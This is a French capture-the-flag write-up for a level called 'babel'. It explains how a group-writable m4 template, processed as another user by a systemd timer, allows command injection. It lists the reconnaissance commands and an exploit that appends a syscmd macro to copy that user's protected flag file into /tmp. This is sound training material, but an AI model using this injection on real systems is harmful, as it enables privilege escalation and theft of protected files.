# Level04 — babel : injection de commande via template m4

## Vulnérabilité
Le service babel (timer systemd, toutes les 30 s, User=flag04) exécute
/opt/snowcrash/level04/babel.sh, qui lance `m4` sur
/var/lib/babel/templates/template.m4. Ce template est writable par le groupe
`babel`, dont level04 est membre. Or m4 peut exécuter des commandes shell
(syscmd/esyscmd) → exécution de code arbitraire en tant que flag04.

## Étapes
1. `id` → groupe `babel` ; README "In the beginning was the Word" → thème m4/Babel.
2. `find / -user flag04` → /var/lib/babel/{output.conf, output.conf.sha256, templates/}.
3. `ls -la /var/lib/babel/` → output.conf/.sha256 en 644 flag04 (NON modifiables),
   mais templates/ et template.m4 en groupe `babel` → modifiables par moi.
4. `cat /opt/snowcrash/level04/babel.sh` → ligne clé : `m4 "$TEMPLATE" > output.conf`,
   exécuté en flag04 via le timer. (La boucle sur *.m4.d est un leurre : non traitée.)

## Exploit
Ajout d'une macro syscmd au template ; m4 l'exécute en tant que flag04 :
$ cat >> /var/lib/babel/templates/template.m4 << 'EOF'
syscmd(`cp /home/flag04/.flag /tmp/flag04.txt; chmod 644 /tmp/flag04.txt')
EOF
# attendre <= 30 s (prochain tick), puis :
$ cat /tmp/flag04.txt